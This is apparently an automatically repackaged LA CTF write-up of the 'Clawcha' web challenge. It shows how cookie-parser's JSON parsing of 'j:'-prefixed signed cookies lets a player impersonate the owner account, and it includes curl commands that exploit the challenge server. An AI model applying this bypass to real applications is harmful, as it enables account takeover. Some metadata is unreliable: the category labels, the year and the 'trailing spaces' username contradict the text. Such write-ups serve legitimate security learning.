# Clawcha Writeup - LA CTF 2025

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D88B2FE0E78FABB8`
> Repository: hax1ng/LACTF2026
> Original path: web/clawcha/README.md
> Source: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/clawcha/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** LACTF 2026
**Difficulty:** 

## Description

Clawcha is a web challenge featuring a gacha claw machine game. You can register an account, log in, and try to grab prizes from the machine. One of those prizes is the flag - but there's a catch: the probability of getting it is 1e-15 (that's 0.000000000000001%). Unless... you're the owner. The owner account r2uwu2 has a 100% chance of grabbing the flag. So our goal is clear: somehow become the owner.

## Concept

This is a classic case of type confusion through implicit parsing. The server validates that we registered as j:"r2uwu2" and signs that value. But a downstream library feature transforms it into something completely different ("r2uwu2"), bypassing the authentication logic. The fix would be to either: Disable JSON cookie parsing if you don't need it Validate the username format (reject anything starting with j:) Check the user exists AFTER all cookie transformations are complete Great challenge that really rewards digging into dependencies!

## Objective

Reproduce the documented solution for Clawcha Writeup - LA CTF 2025 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Recon
- Initial Recon (command 2)
- Initial Recon (command 3)
- The Breakthrough

## Tools

curl

## Phases

### recon: Initial Recon

Looking at the source code (app.js), we see a pretty standard Express.js setup: So the owner's password equals the secret used to sign cookies. If we could crack that secret, we'd win. But it's randomly generated - no luck there. The /claw endpoint checks if you're the owner: And res.locals.user gets set by this middleware:

```javascript
const secret = <REDACTED_SECRET> || crypto.randomBytes(16).toString('hex');

const users = new Map([
  ['r2uwu2', {
    username: 'r2uwu2',
    password: <REDACTED_SECRET>,  // The owner's password is the same as the cookie signing secret!
    owner: true,
  }],
]);

app.use(cookieParser(secret));
```

**Expected:** we see a pretty standard Express.

### recon: Initial Recon (command 2)

Looking at the source code (app.js), we see a pretty standard Express.js setup: So the owner's password equals the secret used to sign cookies. If we could crack that secret, we'd win. But it's randomly generated - no luck there. The /claw endpoint checks if you're the owner: And res.locals.user gets set by this middleware:

```javascript
app.post('/claw', (req, res) => {
  const isOwner = res.locals.user?.owner ?? false;
  const item = inventory.gacha(req.body.item);
  const pulled = (item && (Math.random() < item.probability || isOwner))
    ? item
    : null;
  // ...
});
```

**Expected:** we see a pretty standard Express.

### recon: Initial Recon (command 3)

Looking at the source code (app.js), we see a pretty standard Express.js setup: So the owner's password equals the secret used to sign cookies. If we could crack that secret, we'd win. But it's randomly generated - no luck there. The /claw endpoint checks if you're the owner: And res.locals.user gets set by this middleware:

```javascript
app.use((req, res, next) => {
  if (typeof req.signedCookies.username === 'string') {
    if (users.has(req.signedCookies.username)) {
      res.locals.user = users.get(req.signedCookies.username);
    }
  }
  next();
});
```

**Expected:** we see a pretty standard Express.

### analysis: The Breakthrough

After staring at the code for way too long, I decided to read the cookie-parser library source code. And there it was: Wait... cookie-parser has a feature where any cookie value starting with j: gets automatically JSON-parsed?! This is processed AFTER the cookie signature is verified:

```javascript
function JSONCookie (str) {
  if (typeof str !== 'string' || str.substr(0, 2) !== 'j:') {
    return undefined
  }

  try {
    return JSON.parse(str.slice(2))
  } catch (err) {
    return undefined
  }
}
```

### analysis: The Breakthrough (command 2)

After staring at the code for way too long, I decided to read the cookie-parser library source code. And there it was: Wait... cookie-parser has a feature where any cookie value starting with j: gets automatically JSON-parsed?! This is processed AFTER the cookie signature is verified:

```javascript
req.signedCookies = signedCookies(req.cookies, secrets)
req.signedCookies = JSONCookies(req.signedCookies)  // <-- JSON parsing happens here!
```

### exploitation: The Exploit

Note: On the actual challenge server, the simple j:"r2uwu2" was already taken by other players. I used j:"r2uwu2" (with trailing spaces) since JSON.parse is lenient with whitespace.

```bash
# Register with our sneaky username
curl -c cookies.txt -X POST https://clawcha.chall.lac.tf/login \
  -H "Content-Type: application/json" \
  -d '{"username":"j:\"r2uwu2\"","password":"anything"}'

# Grab the flag
curl -b cookies.txt -X POST https://clawcha.chall.lac.tf/claw \
  -H "Content-Type: application/json" \
  -d '{"item":"flag"}'
```

### flag_recovery: Flag

("maybe the real gacha was life" - deep stuff from a claw machine challenge)

Documented artifact:
<REDACTED_FLAG>

## Failed Approaches / Negative Results

- Prototype pollution - Blocked by the use of Map instead of plain objects
- Timing attacks on password comparison - Didn't work even locally with zero network latency
- Brute forcing the secret - Cookie signatures use HMAC-SHA256, not happening
- Type confusion - All inputs are validated with typeof checks

## Lessons Learned

- Read the library source code - The vulnerability wasn't in the challenge code itself, but in how cookie-parser processes values 2.
- Understand the full data flow - The signed cookie value goes through multiple transformations (unsign → JSON parse) before being used 3.
- "Solve locally first" - Running the code locally let me trace exactly what was happening to my cookie values

## Source

- Repository: `hax1ng/LACTF2026`
- Path: `web/clawcha/README.md`
- Commit: `53a87adf323c6e03326965f13b4286ea2867df82`
- URL: https://github.com/hax1ng/LACTF2026/blob/53a87adf323c6e03326965f13b4286ea2867df82/web/clawcha/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
